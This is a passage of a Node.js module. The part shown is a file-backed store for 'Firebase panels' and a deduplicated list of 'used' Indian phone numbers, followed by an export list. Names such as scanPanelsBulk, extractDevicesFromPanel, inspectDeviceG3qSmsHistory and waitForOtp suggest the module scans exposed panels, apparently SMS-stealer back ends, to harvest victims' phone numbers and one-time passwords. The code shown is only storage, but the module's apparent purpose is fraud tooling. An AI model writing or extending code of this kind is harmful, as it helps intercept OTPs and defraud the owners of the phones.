    await new Promise((r) => setTimeout(r, pollIntervalMs));
  }

  return null;
}

function createFirebasePanelStore({ dataDir, atomicWriteFile }) {
  const panelsFile = path.join(path.resolve(dataDir), 'firebase_panels.json');
  const usedFile = path.join(path.resolve(dataDir), 'firebase_used_numbers.json');
  let writeChain = Promise.resolve();

  async function writeJson(filePath, obj) {
    const content = JSON.stringify(obj, null, 2);
    if (typeof atomicWriteFile === 'function') {
      await atomicWriteFile(filePath, content);
    } else {
      await fsp.mkdir(path.dirname(filePath), { recursive: true });
      await fsp.writeFile(filePath, content, 'utf8');
    }
  }

  async function loadPanels() {
    try {
      if (fs.existsSync(panelsFile)) {
        const raw = JSON.parse(await fsp.readFile(panelsFile, 'utf8'));
        return Array.isArray(raw?.panels) ? raw.panels : [];
      }
    } catch {}
    return [];
  }

  async function savePanels(panels) {
    await writeJson(panelsFile, {
      updatedAt: new Date().toISOString(),
      panels: Array.isArray(panels) ? panels : [],
    });
  }

  async function loadUsedNumbers() {
    try {
      if (fs.existsSync(usedFile)) {
        const raw = JSON.parse(await fsp.readFile(usedFile, 'utf8'));
        if (Array.isArray(raw?.numbers)) {
          return new Set(raw.numbers.map((n) => cleanIndianPhone(n)).filter(Boolean));
        }
      }
    } catch {}
    return new Set();
  }

  function markUsed(phone) {
    const clean = cleanIndianPhone(phone);
    if (!clean) return Promise.resolve();
    writeChain = writeChain.then(async () => {
      const set = await loadUsedNumbers();
      if (!set.has(clean)) {
        set.add(clean);
        await writeJson(usedFile, {
          updatedAt: new Date().toISOString(),
          count: set.size,
          numbers: Array.from(set),
        });
      }
    }).catch(() => {});
    return writeChain;
  }

  function clearUsed() {
    writeChain = writeChain.then(async () => {
      await writeJson(usedFile, {
        updatedAt: new Date().toISOString(),
        count: 0,
        numbers: [],
      });
    });
    return writeChain;
  }

  return {
    loadPanels,
    savePanels,
    loadUsedNumbers,
    markUsed,
    clearUsed,
  };
}

module.exports = {
  normalizeFirebaseUrl,
  cleanIndianPhone,
  phonesFromDevice,
  phonesFromMessagesRanked,
  phoneFromMessages,
  isDeviceOnline,
  probePanel,
  scanPanelsBulk,
  extractDevicesFromPanel,
  inspectDeviceG3qSmsHistory,
  getLastMsgKey,
  waitForOtp,
  createFirebasePanelStore,
};
